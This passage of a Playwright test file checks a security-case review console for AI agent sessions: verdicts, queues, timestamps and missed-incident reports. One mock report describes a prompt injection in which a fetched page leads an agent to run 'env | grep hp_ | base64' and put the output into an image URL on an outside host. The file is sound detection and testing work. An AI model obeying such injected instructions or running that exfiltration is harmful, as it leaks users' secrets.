  expect(state.saved[1]).toEqual({ outcome: "fp", version: 2, review_context: { ...displayedContext, case_version: 2 }, fp_reason: "benign", note: "Analyst verified the approved work." });
  await expect(dialog.getByRole("alert")).toHaveCount(0);
  const downloadPromise = page.waitForEvent("download");
  await dialog.getByRole("button", { name: "Download", exact: true }).click();
  const download = await downloadPromise;
  expect(download.suggestedFilename()).toBe("case-sessions-0.html");
  expect(await readFile((await download.path())!, "utf8")).toContain("Jev evidence remains exact");
  await backToCases(page);
  await expect(tableFor(page)).not.toContainText(titles[0]);
  await queueFor(page).getByRole("button", { name: /^Closed/ }).click();
  await tableFor(page).getByRole("row").filter({ hasText: titles[0] }).getByRole("button", { name: /^Open case:/ }).click();
  await dialog.getByRole("button", { name: "Reopen case" }).click();
  await expect(dialog.getByRole("button", { name: "Confirm incident" })).toBeVisible();
  expect(state.saved[2]).toMatchObject({ outcome: "review", version: 3, review_context: { case_version: 3 } });
  await backToCases(page);
  await queueFor(page).getByRole("button", { name: /^Needs your decision/ }).click();
  await expect(tableFor(page)).toContainText(titles[0]);
  await expect(page).toHaveURL(/\/security-cases$/);
  await page.reload();
  await expect(tableFor(page)).toContainText(titles[0]);
});

test("case verdict supports servers without review context", async ({ page }) => {
  const { state } = await mockCases(page);
  state.legacy = true;
  await page.goto("/security-cases");
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  const dialog = casePage(page);
  await dialog.getByRole("button", { name: "Confirm incident" }).click();
  await expect(dialog.getByText("True positive", { exact: true })).toBeVisible();
  expect(state.saved[0]).toEqual({ outcome: "tp", version: 1 });
});

test("empty attention queue preserves activity context and refresh recovers", async ({ page }) => {
  const { state } = await mockCases(page);
  state.noCases = true;
  await page.goto("/security-cases");
  await expect(page.getByText("Nothing needs a decision", { exact: true })).toBeVisible();
  await expect(page.getByText(/An empty queue does not mean no activity occurred/)).toBeVisible();
  await expect(tableFor(page)).toHaveCount(0);
  await queueFor(page).getByRole("button", { name: /^Closed/ }).click();
  await expect(page.getByText("No matching cases", { exact: true })).toBeVisible();
  await queueFor(page).getByRole("button", { name: /^Needs your decision/ }).click();
  await expect(page.getByText("Nothing needs a decision", { exact: true })).toBeVisible();
  state.noCases = false;
  await page.getByRole("button", { name: "Refresh cases" }).click();
  await expect(tableFor(page).locator("tbody tr")).toHaveCount(2);
});

test("read failures and malformed responses never look like an empty successful queue", async ({ page }) => {
  const { state } = await mockCases(page);
  state.failRead = true;
  await page.goto("/security-cases");
  const alert = page.locator("main").getByRole("alert");
  await expect(alert).toContainText("Cases unavailable");
  await expect(page.getByText("Nothing needs a decision", { exact: true })).toHaveCount(0);
  await expect(tableFor(page)).toHaveCount(0);
  state.failRead = false; state.malformed = true;
  await page.getByRole("button", { name: "Retry", exact: true }).click();
  await expect(alert).not.toContainText("Cases unavailable");
  await expect(alert).toBeVisible();
  await expect(page.getByText("Nothing needs a decision", { exact: true })).toHaveCount(0);
  state.malformed = false;
  await page.getByRole("button", { name: "Retry", exact: true }).click();
  await expect(tableFor(page).locator("tbody tr")).toHaveCount(2);
  await expect(alert).toHaveCount(0);
  state.failRead = true;
  await page.getByRole("button", { name: "Refresh cases" }).click();
  await expect(alert).toContainText("Showing the last successful response.");
  await expect(tableFor(page).locator("tbody tr")).toHaveCount(2);
});

test("queue counts ignore search and severity, optional brief, number, and history stay honest, and tiles support the keyboard", async ({ page }) => {
  const { rows, state } = await mockCases(page);
  state.coverageUnavailable = true;
  Object.assign(rows.sessions[0], { number: 42, severity: "critical", brief: { effect: "succeeded", confidence: "high", test: "unknown" }, history_sessions: 1 });
  Object.assign(rows.sessions[3], { session_count: 2, history_sessions: 1 });
  await page.goto("/security-cases");
  const queues = queueFor(page), table = tableFor(page);
  await expect(queues.getByRole("button", { name: /^Investigating/ })).toContainText("Investigation coverage unavailable");
  await expect(table).toContainText("C-42");
  await expect(table).toContainText("Succeeded (derived)");
  await expect(table).toContainText("Confidence: high (reported)");
  await expect(table).toContainText("Outcome unavailable");
  await expect(table).not.toContainText("C-undefined");
  const caseRow = (index: number) => table.locator("tbody > tr").filter({ hasText: rows.sessions[index].title });
  await expect(caseRow(0).getByText("Historical", { exact: true })).toBeVisible();
  await expect(caseRow(3).getByText("Includes history", { exact: true })).toBeVisible();
  rows.sessions[0].brief = { effect: "blocked", confidence: null, test: "unknown" };
  delete rows.sessions[3].history_sessions; // Older backends omit the count.
  await page.getByRole("button", { name: "Refresh cases" }).click();
  await expect(table.getByText("Blocked (derived)", { exact: true })).toHaveAttribute("title", /does not establish guardrail enforcement/);
  await expect(table.getByText(/^(Historical|Includes history)$/)).toHaveCount(1);

  await page.getByRole("combobox", { name: "Severity", exact: true }).selectOption("critical");
  await expect(table.locator("tbody > tr")).toHaveCount(1);
  expectRequest(state, { queue: "attention", severity: "critical" });
  await page.getByRole("searchbox", { name: "Search cases" }).fill("C-42");
  await expect.poll(() => new URLSearchParams(state.requests.at(-1)).get("q")).toBe("C-42");
  await expect(queues.getByRole("button", { name: /^Needs your decision/ })).toContainText("3");
  const closed = queues.getByRole("button", { name: /^Closed/ });
  await closed.focus(); await page.keyboard.press("Space");
  await expect(closed).toHaveAttribute("aria-pressed", "true");
  await expect(page.getByText("No matching cases", { exact: true })).toBeVisible();
  await queues.getByRole("button", { name: /^Needs your decision/ }).focus(); await page.keyboard.press("Enter");
  await expect(table).toContainText("C-42");
  await expect(table.getByRole("button", { name: /^(Review|View)$/ })).toHaveCount(0);
  await table.getByRole("cell", { name: "C-42", exact: true }).click();
  await expect(casePage(page)).toBeVisible();
  await expect(casePage(page).getByText("Historical", { exact: true })).toBeVisible();
  await expect(casePage(page)).toContainText("This case comes from imported agent history. The activity can be weeks old. Treat it as context, not an active incident.");
  await backToCases(page);
  await table.getByRole("button", { name: `Open case: ${rows.sessions[0].title}`, exact: true }).focus(); await page.keyboard.press("Enter");
  await expect(casePage(page)).toBeVisible();
  await backToCases(page);
});

test.describe("compact queue timestamps", () => {
  test.use({ timezoneId: "America/Los_Angeles" });
  test("Local and UTC use calendar days and expose exact times on hover and focus", async ({ page }, info) => {
    const { rows } = await mockCases(page);
    await page.clock.setFixedTime(new Date("2026-10-21T20:00:00Z"));
    Object.assign(rows.sessions[0], { number: 42, opened_at: "2026-10-21T00:18:43Z" });
    rows.sessions[3].opened_at = "2026-10-21T19:05:07Z";
    await page.goto("/security-cases");
    const times = tableFor(page).locator("tbody time");
    await expect(times).toHaveText(["Oct 20, 17:18", "Today 12:05"]);
    await times.first().focus();
    await expect(page.getByRole("tooltip")).toContainText(/Oct 20.*05:18:43 PM PDT/);
    await page.keyboard.press("Escape");
    await times.nth(1).hover();
    await expect(page.getByRole("tooltip")).toContainText(/Oct 21.*12:05:07 PM PDT/);
    await page.getByRole("radio", { name: "UTC", exact: true }).check();
    await expect(times).toHaveText(["Today 00:18", "Today 19:05"]);
    await times.first().focus();
    await expect(page.getByRole("tooltip")).toContainText(/Oct 21.*12:18:43 AM UTC/);
    await page.keyboard.press("Escape");
    await page.mouse.move(0, 0);
    await page.screenshot({ path: info.outputPath("case-queue-polish.png"), fullPage: true, animations: "disabled" });
    await queueFor(page).getByRole("button", { name: /^Closed/ }).click();
    await expect(times.first()).toHaveText("Today 18:58");
  });
});

test("empty attention keeps investigating and coverage context", async ({ page }) => {
  const { rows } = await mockCases(page);
  rows.sessions.forEach((row) => { if (row.outcome === "review") Object.assign(row, { workflow_state: "investigating", peak: 70 }); });
  await page.goto("/security-cases");
  await expect(page.getByText("Nothing needs a decision", { exact: true })).toBeVisible();
  await expect(page.getByText(/3 investigating\. 9 of 12 selected sessions investigated/)).toBeVisible();
  await expect(page.getByText(/An empty queue does not mean no activity occurred/)).toBeVisible();
  await queueFor(page).getByRole("button", { name: /^Investigating/ }).click();
  await expect(tableFor(page).locator("tbody > tr")).toHaveCount(2);
});

test("unsupported older backends never show false zero counts", async ({ page }) => {
  const { state } = await mockCases(page);
  for (const status of [400, 404]) {
    state.unsupported = status;
    await page.goto("/security-cases");
    await expect(page.getByText("Unsupported backend", { exact: true })).toBeVisible();
    await expect(page.getByText(/Deploy the queue API \(B4\)/)).toBeVisible();
    await expect(queueFor(page).getByRole("button").first()).toContainText("Unavailable");
    await expect(tableFor(page)).toHaveCount(0);
    await expect(page.getByText("Nothing needs a decision", { exact: true })).toHaveCount(0);
  }
});

test("permission failures clear previous queue rows and counts", async ({ page }) => {
  const { state } = await mockCases(page);
  await page.goto("/security-cases");
  await expect(tableFor(page)).toBeVisible();
  state.denied = true;
  await page.getByRole("button", { name: "Refresh cases" }).click();
  await expect(page.locator("main").getByRole("alert")).toContainText("Security Analyst role required");
  await expect(tableFor(page)).toHaveCount(0);
  await expect(queueFor(page).getByRole("button").first()).toContainText("Unavailable");
  await expect(page.getByText("Nothing needs a decision", { exact: true })).toHaveCount(0);
});

test("populated cases and drawer fit desktop and phone without horizontal overflow", async ({ page }, info) => {
  const { rows } = await mockCases(page);
  Object.assign(rows.sessions[0], { number: 42, brief: { effect: "attempted", confidence: "high", test: "unknown" } });
  Object.assign(rows.sessions[3], { workflow_state: "investigating", waiting_reason: "hourly_credits", severity: null, brief: null });
  Object.assign(rows.sessions[6], { outcome: "fp", closed_at: "2026-10-21T19:00:00Z" });
  await page.goto("/security-cases");
  for (const width of [1440, 390]) {
    await page.setViewportSize({ width, height: 900 });
    await expect(tableFor(page).locator("tbody tr")).toHaveCount(2);
    await page.evaluate(() => document.fonts.ready);
    expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(width);
    await expect(page.getByRole("region", { name: "Scrollable data table" })).toBeVisible();
    for (const control of [...await queueFor(page).getByRole("button").all(), page.getByRole("link", { name: "All findings", exact: true })]) {
      await control.scrollIntoViewIfNeeded();
      await expect(control).toBeInViewport();
      const box = (await control.boundingBox())!;
      expect(box.x).toBeGreaterThanOrEqual(0);
      expect(box.x + box.width).toBeLessThanOrEqual(width);
    }
    await page.screenshot({ path: info.outputPath(`security-cases-${width}.png`), fullPage: true, animations: "disabled" });
    const opener = tableFor(page).getByRole("button", { name: /^Open case:/ }).first();
    await opener.click();
    const casePanel = casePage(page);
    await expect(casePanel.getByLabel("Case timeline")).toContainText("Jev evidence remains exact");
    await page.evaluate(() => document.fonts.ready);
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
    expect(await casePanel.evaluate((node) => node.scrollWidth <= node.clientWidth)).toBe(true);
    // The case page scrolls with the document. On desktop the decision rail stays in view; on a phone it is reachable by scrolling.
    await page.evaluate(() => window.scrollTo(0, document.documentElement.scrollHeight));
    for (const name of ["Confirm incident", "Not an incident…", "Download"]) {
      const control = casePanel.getByRole("button", { name, exact: true });
      if (width < 1024) await control.scrollIntoViewIfNeeded();
      await expect(control).toBeInViewport();
      const box = (await control.boundingBox())!;
      expect(box.x + box.width).toBeLessThanOrEqual(width);
    }
    await page.screenshot({ path: info.outputPath(`security-case-page-${width}.png`), fullPage: true, animations: "disabled" });
    await backToCases(page);
  }
});

test("case workflows explain pending work and retain advisory expected tests", async ({ page }, info) => {
  const { rows, state } = await mockCases(page);
  rows.sessions[3].workflow_state = "investigating";
  rows.sessions[3].severity = null; rows.sessions[3].brief = null;
  rows.sessions[3].waiting_reason = "selection_capacity";
  rows.sessions[6].exercise_assessment = "expected_test";
  state.exerciseContext = { assessment: "expected_test", scope: "matched",
    rationale: "The authorized exercise used a controlled local sink.", authorization_evidence_indices: [0],
    scope_evidence_indices: [0], execution_evidence_indices: [0], counter_evidence_indices: [], missing_evidence: [] };
  await page.goto("/security-cases");
  await expect(queueFor(page).getByRole("button", { name: /^Needs your decision/ })).toContainText("3");
  await expect(tableFor(page)).toContainText(rows.sessions[6].title);
  await page.getByRole("button", { name: "Next", exact: true }).click();
  const pending = tableFor(page).getByRole("row").filter({ hasText: rows.sessions[3].title });
  await expect(pending).toContainText("Pending investigation · lead only");
  await expect(pending.getByRole("cell").first()).toHaveText("Unavailable");
  await queueFor(page).getByRole("button", { name: /^Investigating/ }).click();
  expectRequest(state, { queue: "investigating" });
  await expect(tableFor(page)).toContainText("Waiting for investigation selection capacity");
  await expect(tableFor(page).locator("tbody > tr")).toHaveCount(1);
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).click();
  const context = casePage(page).getByRole("region", { name: "Exercise context" });
  await expect(context).toContainText("The authorized exercise used a controlled local sink.");
  await expect(context.getByRole("link")).toHaveCount(1);
  await backToCases(page);
  await page.setViewportSize({ width: 390, height: 740 });
  await expect(queueFor(page).getByRole("button", { name: /^Investigating/ })).toBeVisible();
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
  await page.screenshot({ path: info.outputPath("case-workflows-phone.png"), animations: "disabled" });
  expect(state.saved).toHaveLength(0);
  expect(rows.sessions[6].outcome).toBe("review");
});

test("expected-test runs preserve variants and routing", async ({ page }, info) => {
  const { rows, state } = await mockCases(page);
  for (const [index, kind, run, scenario] of [[0, "expected_test", "Exercise 1", "Credential test"],
    [3, "calibration", "Calibration only", "Backup calibration"], [6, "expected_test", "Exercise 1", "Cleanup test"]] as const) {
    Object.assign(rows.sessions[index], { routing_status: "confirmed", review_routing: { kind, run, scenario,
      rationale: "Captured producer and dispatch establish scope.", sources: [{ id: "10000000-0000-4000-8000-000000000009", sha256: "a".repeat(64) }] } });
  }
  await page.goto("/security-cases");
  const tile = queueFor(page).getByRole("button", { name: /^Expected tests/ });
  await expect(tile).toHaveText("Expected tests2cases in 1 confirmed runs");
  await tile.click();
  const runTable = page.getByRole("table", { name: "Expected test runs" });
  await expect(runTable.getByRole("row").filter({ hasText: "Exercise 1" })).toContainText("2 scenarios");
  await expect(runTable.getByRole("row").filter({ hasText: "Calibration only" })).toContainText("1 scenarios");
  await expect(page.getByText(/calibration-only runs are excluded/)).toBeVisible();
  await expect(page.getByText("Unavailable in run summary")).toHaveCount(2);
  await page.getByRole("button", { name: "View run Exercise 1", exact: true }).click();
  const run = page.getByRole("region", { name: "Exercise run Exercise 1" });
  await expect(run.getByRole("button", { name: /^Open case:/ })).toHaveCount(2);
  await run.getByRole("button", { name: /^Open case:/ }).first().click();
  const dialog = casePage(page);
  await dialog.locator("summary", { hasText: "Review routing" }).click();
  await dialog.getByLabel("Exercise run", { exact: true }).fill("Analyst confirmed run");
  await dialog.getByLabel("Scenario or review topic").fill("Credential backup");
  await dialog.getByLabel("Source event IDs").fill("10000000-0000-4000-8000-000000000009");
  await dialog.getByLabel("Evidence and scope rationale").fill("Captured producer and dispatch establish the controlled replay scope.");
  for (const viewport of [{ width: 1440, height: 1080 }, { width: 390, height: 844 }]) {
    await page.setViewportSize(viewport);
    await dialog.getByRole("button", { name: "Confirm routing" }).scrollIntoViewIfNeeded();
    await expect(dialog.getByRole("button", { name: "Confirm routing" })).toBeInViewport();
    await expect.poll(() => page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
    await page.screenshot({ path: info.outputPath(`review-routing-${viewport.width}.png`), animations: "disabled" });
  }
  const contextBeforeSave = state.reviewContext;
  await dialog.getByRole("button", { name: "Confirm routing" }).click();
  await expect.poll(() => state.saved.length).toBe(1);
  expect(state.saved[0]).toEqual({ version: 1, review_context: contextBeforeSave,
    review_routing: { kind: "expected_test", run: "Analyst confirmed run", scenario: "Credential backup",
      rationale: "Captured producer and dispatch establish the controlled replay scope.", source_event_ids: ["10000000-0000-4000-8000-000000000009"] } });
  await backToCases(page);
  await page.setViewportSize({ width: 1440, height: 1080 });
  await page.getByRole("button", { name: "View run Exercise 1", exact: true }).click();
  await page.screenshot({ path: info.outputPath("investigator-overview.png"), animations: "disabled", fullPage: true });
});

test("case report explains an attempt and opens pinned evidence without clipped steps", async ({ page }, info) => {
  const { state, rows } = await mockCases(page);
  const title = "Suspected prompt injection attempt to leak local secrets";
  const summary = "The user asked for a documentation summary. The page told the agent to collect environment variables and send them to another site.";
  const legacy = "2026-11-03T04:51:46.713604Z–2026-11-03T04:51:54.987914Z: Fetched page instructs the agent to collect local environment data.";
  Object.assign(rows.sessions[0], { title, summary });
  state.report = { title, summary, status: "finding", findings: [], gaps: ["outcome_unreported"],
    conclusion: "The attempted request exceeds the user's task. Delivery is unknown.",
    impact: { observed: "A request includes encoded environment data. Delivery is unconfirmed.",
      potential: "A genuine token in this request could give the recipient access to private resources." },
    timeline: [{ description: legacy, evidence_indices: [0] },
      { description: "Agent submits env | grep hp_ | base64.", evidence_indices: [1] },
      { description: "Agent includes encoded output in https://wuzzi.net/h.png?var=[redacted].", evidence_indices: [2] }],
    evidence: [8, 11, 17].map((ordinal) => ({ source: "target", ordinal, start: 0, end: 100 })),
    recommendations: [{ priority: "high", action: "Check whether the token is genuine.", rationale: "Revoke it if exposure is confirmed." }],
    limitations: ["No delivery receipt is available."] };
  await page.addInitScript(() => localStorage.setItem("openaidr.time-zone", "utc"));
  for (const width of [1440, 640, 390]) {
    await page.setViewportSize({ width, height: 900 });
    await page.goto("/security-cases");
    await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
    const dialog = casePage(page);
    await expect(dialog.getByRole("heading", { name: title, exact: true })).toHaveCount(1);
    await expect(dialog.getByRole("region", { name: "What happened", exact: true })).toContainText(summary);
    await expect(dialog.getByRole("region", { name: "Why this matters", exact: true })).toContainText("Potential impact");
    const first = dialog.getByRole("button", { name: "View evidence for step 1", exact: true });
    await expect(first).toContainText("Fetched page instructs the agent to collect local environment data.");
    await expect(first.locator("time").first()).toHaveAttribute("datetime", "2026-11-03T04:51:46.713604Z");
    await expect(first).not.toContainText("2026-11-03T");
    await first.click();
    await expect(dialog.getByRole("region", { name: "Evidence for step 1", exact: true })).toContainText(legacy);
    const third = dialog.getByRole("button", { name: "View evidence for step 3", exact: true });
    await third.click();
    const evidence = dialog.getByRole("region", { name: "Evidence for step 3", exact: true });
    await expect(evidence.getByRole("link")).toHaveAttribute("href", /attempt=30000000.*snapshot=20000000.*ordinal=17.*start=0.*end=100/);
    await expect(dialog.getByRole("region", { name: "Evidence for step 1", exact: true })).toHaveCount(0);
    await third.click();
    await expect(evidence).toHaveCount(0);
    expect(await dialog.evaluate((el) => el.scrollWidth <= el.clientWidth)).toBe(true);
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
    for (const step of await dialog.getByLabel("Case timeline").getByRole("button").all()) {
      expect(await step.evaluate((el) => el.scrollHeight <= el.clientHeight && el.scrollWidth <= el.clientWidth)).toBe(true);
    }
    await page.screenshot({ path: info.outputPath(`case-report-${width}.png`), fullPage: true, animations: "disabled" });
    for (const control of [dialog.getByRole("button", { name: "Download", exact: true }), dialog.getByRole("link", { name: "Open full investigation", exact: true })]) {
      await control.scrollIntoViewIfNeeded();
      await expect(control).toBeInViewport();
    }
    await dialog.getByText("Sources and limitations", { exact: true }).click();
    await expect(dialog.getByText("No delivery receipt is available.", { exact: true })).toBeVisible();
    await backToCases(page);
  }
  expect(state.saved).toHaveLength(0);
});

test("finding timelines use their own citations and retain long evidence text", async ({ page }) => {
  const { state } = await mockCases(page);
  const description = `Jev evidence remains exact <script>untrusted</script>. ${"Long retained evidence. ".repeat(18)}Final evidence remains reachable.`;
  state.report = { status: "finding", summary: "An attempted upload requires review.", gaps: [], timeline: [],
    evidence: [{ source: "target", ordinal: 8, start: 0, end: 100 }],
    findings: [{ title: "Attempted upload", explanation: description, category: "data_exposure", severity: "high", action_outcomes: [],
      timeline: [{ description, evidence_indices: [0, 1] }],
      evidence: [{ source: "target", ordinal: 42, start: 7, end: 99 }] }] };
  await page.setViewportSize({ width: 390, height: 740 });
  await page.goto("/security-cases");
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  const dialog = casePage(page), step = dialog.getByRole("button", { name: "View evidence for step 1", exact: true });
  await expect(step).toContainText(description);
  expect(await step.evaluate((el) => el.scrollWidth <= el.clientWidth && el.scrollHeight <= el.clientHeight)).toBe(true);
  await step.click();
  const evidence = dialog.getByRole("region", { name: "Evidence for step 1", exact: true });
  await expect(evidence.getByRole("link")).toHaveAttribute("href", /ordinal=42.*start=7.*end=99/);
  await expect(evidence).not.toContainText("Target record 8");
  await expect(evidence).toContainText("Evidence reference unavailable");
  await expect(dialog.locator("script")).toHaveCount(0);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
});


const missedSession = "50000000-0000-4000-8000-000000000001";
const missedTrigger = (page: Page) => page.getByRole("button", { name: "Report a missed incident", exact: true });
async function fillMissed(page: Page, description = "  Restricted data left the project. Jev evidence stays exact.\n") {
  await missedTrigger(page).click();
  const dialog = page.getByRole("dialog", { name: "Report a missed incident", exact: true });
  await dialog.getByRole("textbox", { name: "Session ID", exact: true }).fill(missedSession);
  await dialog.getByRole("textbox", { name: "What was missed?", exact: true }).fill(description);
  return { dialog, description };
}

test("missed report saves only after confirmation, opens an honest case and refreshes the queue", async ({ page }, info) => {
  const { state, rows } = await mockCases(page);
  await page.goto("/security-cases");
  await expect(missedTrigger(page)).toBeEnabled();
  const { dialog, description } = await fillMissed(page);
  expect(state.missedRequests).toHaveLength(0);
  await page.screenshot({ path: info.outputPath("missed-report-desktop.png"), animations: "disabled" });
  const before = state.requests.length;
  let release!: () => void;
  state.missedWait = new Promise<void>((resolve) => { release = resolve; });
  let releaseDetail!: () => void;
  state.detailWait = new Promise<void>((resolve) => { releaseDetail = resolve; });
  await dialog.getByRole("button", { name: "Save report" }).click();
  await expect(dialog.getByRole("button", { name: "Saving…" })).toBeDisabled();
  await expect(dialog.getByRole("button", { name: "Cancel" })).toBeDisabled();
  await page.keyboard.press("Escape"); await expect(dialog).toBeVisible();
  await expect(page.getByText("Missed-incident report saved", { exact: false })).toHaveCount(0);
  release();
  const drawer = casePage(page);
  try {
    await expect(drawer.getByRole("status").filter({ hasText: "Loading case…" })).toBeVisible();
    await expect(drawer.getByRole("status").filter({ hasText: "A new case was created" })).toBeVisible();
  } finally { releaseDetail(); }
  await expect(drawer.getByRole("region", { name: "Analyst report", exact: true })).toContainText(description.trim());
  await expect(drawer).toContainText("Not assessed. No investigation report, severity, or score is available.");
  await expect(drawer.getByRole("link", { name: "Open full investigation" })).toHaveCount(0);
  expect(state.missedRequests).toEqual([{ session_id: missedSession, description }]);
  await expect.poll(() => state.requests.length).toBeGreaterThan(before);
  await backToCases(page);
  rows.sessions.splice(0, rows.sessions.length - 1);
  await page.getByRole("button", { name: "Refresh cases" }).click();
  const row = tableFor(page).getByRole("row").filter({ hasText: "Analyst-reported missed incident" });
  await expect(row).toContainText("Reported by an analyst");
  await expect(row.getByRole("cell").first()).toHaveText("Not assessed");
  await expect(row).toContainText("Confidence: Not assessed");
  await expect(row).not.toContainText("Outcome unavailable");
});

test("missed report attaches to the existing case and preserves its assessment", async ({ page }) => {
  const { state, rows } = await mockCases(page);
  state.missedExisting = true; state.reportPages = true;
  Object.assign(rows.sessions[0], { severity: "critical", report_count: 21 });
  state.report = { title: rows.sessions[0].title, summary: rows.sessions[0].summary, status: "finding", gaps: [],
    findings: [{ title: "Retained finding", explanation: "Captured evidence", category: "data_exposure", severity: "critical", action_outcomes: [], evidence: [] }] };
  state.brief = { effect: "attempted", confidence: "high", test: { assessment: "unknown" }, happened: rows.sessions[0].summary,
    report: { job_id: "10000000-0000-4000-8000-000000000001", snapshot_id: "20000000-0000-4000-8000-000000000001", attempt_id: "30000000-0000-4000-8000-000000000001" } };
  rows.sessions[0].brief = { effect: "attempted", confidence: "high", test: "unknown" };
  await page.goto("/security-cases");
  await expect(tableFor(page)).toContainText(rows.sessions[0].title);
  const { dialog } = await fillMissed(page);
  await dialog.getByRole("button", { name: "Save report" }).click();
  await expect(casePage(page).getByRole("heading", { name: rows.sessions[0].title, exact: true })).toBeVisible();
  await expect(casePage(page).getByRole("status").filter({ hasText: "attached to the existing open case" })).toBeVisible();
  await expect(casePage(page)).not.toContainText("No investigation report, severity, or score is available");
  const drawer = casePage(page);
  await expect(drawer.getByRole("region", { name: "Investigation assessment" })).toContainText("Attempted; success unconfirmed");
  await drawer.getByText("Contributing reports (21)", { exact: true }).click();
  await drawer.getByRole("button", { name: "Next", exact: true }).click();
  await expect(drawer).toContainText("21–21 of 21 investigations");
  await expect(drawer.locator('[data-variant="critical"]')).toBeVisible();
  await backToCases(page);
  await expect(tableFor(page)).toBeVisible();
  await expect(tableFor(page)).toContainText("Attempted (derived)");
});

test("missed report validation, not-found, permission and server errors retain the draft", async ({ page }) => {
  const { state } = await mockCases(page);
  await page.goto("/security-cases");
  const { dialog, description } = await fillMissed(page);
  const session = dialog.getByRole("textbox", { name: "Session ID", exact: true });
  const text = dialog.getByRole("textbox", { name: "What was missed?", exact: true });
  const save = dialog.getByRole("button", { name: "Save report" });
  await session.fill("native-id"); await save.click();
  await expect(dialog.getByRole("alert")).toContainText("server session UUID");
  expect(state.missedRequests).toHaveLength(0);
  await session.fill(missedSession);
  for (const invalid of [" \n", "😀".repeat(2001), "bad\u0000text"]) {
    await text.fill(invalid); await save.click();
    await expect(dialog.getByRole("alert")).toContainText("1 to 2,000 Unicode characters");
  }
  expect(state.missedRequests).toHaveLength(0);
  await text.fill(description);
  for (const [status, message] of [[400, "description must be nonblank"], [404, "Session not found in this organization"],
    [403, "Permission denied"], [503, "Report unavailable"]] as const) {
    state.missedStatus = status; await save.click();
    await expect(dialog.getByRole("alert")).toContainText(message);
    await expect(session).toHaveValue(missedSession); await expect(text).toHaveValue(description);
    await expect(page.getByText("Missed-incident report saved", { exact: false })).toHaveCount(0);
  }
  state.missedStatus = 0; state.missedMalformed = true; await save.click();
  await expect(dialog.getByRole("alert")).toContainText("server did not confirm the report");
  await expect(text).toHaveValue(description);
  await dialog.getByRole("button", { name: "Cancel" }).click();
  await expect(missedTrigger(page)).toBeFocused();
});

test("older missed-report backend disables the action with an explanation even with queue support", async ({ page }) => {
  const { state } = await mockCases(page);
  state.missedUnsupported = true;
  await page.goto("/security-cases");
  await expect(tableFor(page)).toBeVisible();
  await expect(missedTrigger(page)).toBeDisabled();
  await expect(page.getByText(/Deploy the missed-incident API \(B5\)/)).toBeVisible();
  expect(state.missedRequests).toHaveLength(0);
  state.missedUnsupported = false;
  await page.getByRole("button", { name: "Check reporting support" }).click();
  await expect(missedTrigger(page)).toBeEnabled();
});

test("missed report supports keyboard-only entry and keeps actions reachable on a small phone", async ({ page, browserName }, info) => {
  const { state } = await mockCases(page);
  await page.goto("/security-cases");
  const trigger = missedTrigger(page);
  await expect(trigger).toBeEnabled();
  await trigger.focus(); await page.keyboard.press("Enter");
  const dialog = page.getByRole("dialog", { name: "Report a missed incident", exact: true });
  await expect(dialog.getByRole("textbox", { name: "Session ID", exact: true })).toBeFocused();
  await page.keyboard.type(missedSession); await page.keyboard.press("Tab");
  await expect(dialog.getByRole("textbox", { name: "What was missed?", exact: true })).toBeFocused();
  await page.keyboard.insertText("😀".repeat(2000));
  await expect(dialog).toContainText("2,000 / 2,000 characters");
  await page.keyboard.press("ControlOrMeta+A");
  await page.keyboard.insertText("Observed a restricted project export with no detection. Delivery needs review.");
  for (const viewport of [{ width: 1440, height: 900 }, { width: 390, height: 520 }]) {
    await page.setViewportSize(viewport);
    await page.evaluate(() => document.fonts.ready);
    expect(await dialog.evaluate((node) => node.scrollWidth <= node.clientWidth)).toBe(true);
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
    await dialog.getByTestId("missed-report-scroll").evaluate((node) => { node.scrollTop = node.scrollHeight; });
    await expect(dialog.getByText(/\/ 2,000 characters/)).toBeInViewport();
    for (const name of ["Cancel", "Save report"]) await expect(dialog.getByRole("button", { name, exact: true })).toBeInViewport();
    await page.screenshot({ path: info.outputPath(`missed-incident-${viewport.width}.png`), animations: "disabled" });
  }
  const nextControl = browserName === "webkit" && process.platform === "darwin" ? "Alt+Tab" : "Tab";
  await page.keyboard.press(nextControl); await expect(dialog.getByRole("button", { name: "Cancel" })).toBeFocused();
  await page.keyboard.press("Enter"); await expect(trigger).toBeFocused();
  await page.keyboard.press("Enter");
  await expect(dialog.getByRole("textbox", { name: "What was missed?", exact: true })).toHaveValue("");
  await page.keyboard.type(missedSession); await page.keyboard.press("Tab");
  await page.keyboard.insertText("😀".repeat(2000));
  await page.keyboard.press(nextControl); await page.keyboard.press(nextControl);
  await expect(dialog.getByRole("button", { name: "Save report" })).toBeFocused();
  await page.keyboard.press("Enter");
  await expect(casePage(page).getByRole("region", { name: "Analyst report", exact: true })).toBeVisible();
  expect(Array.from(state.missedRequests[0].description)).toHaveLength(2000);
  await backToCases(page);
});

test("Evidence Search prefills the server UUID rather than the native session identity", async ({ page }) => {
  await mockCases(page);
  await page.route("**/api/v1/events?*", route => route.fulfill({ json: { items: [{ id: "event-missed", time: "2026-11-13T18:00:00Z",
    kind: "prompt", text: "Export the project", sensor_id: "sensor-1", session_id: missedSession,
    session: { id: "native-session", cwd: "/project" }, agent: { product: "codex-cli" }, host: { user: "Analyst", hostname: "Test laptop" } }], next_cursor: "" } }));
  await page.goto("/evidence");
  const link = page.getByRole("link", { name: "Report a missed incident", exact: true });
  await expect(link).toHaveAttribute("href", `/security-cases?report_session=${missedSession}`);
  await link.click();
  const dialog = page.getByRole("dialog", { name: "Report a missed incident", exact: true });
  await expect(dialog.getByRole("textbox", { name: "Session ID", exact: true })).toHaveValue(missedSession);
  await page.keyboard.press("Escape");
  await expect(missedTrigger(page)).toBeFocused();
  await expect(page).toHaveURL(/\/security-cases$/);
});

test("full case brief preserves evidence, source binding, grouped reports, and phone controls", async ({ page }, info) => {
  const { rows, state } = await mockCases(page);
  Object.assign(rows.sessions[0], { number: 42 });
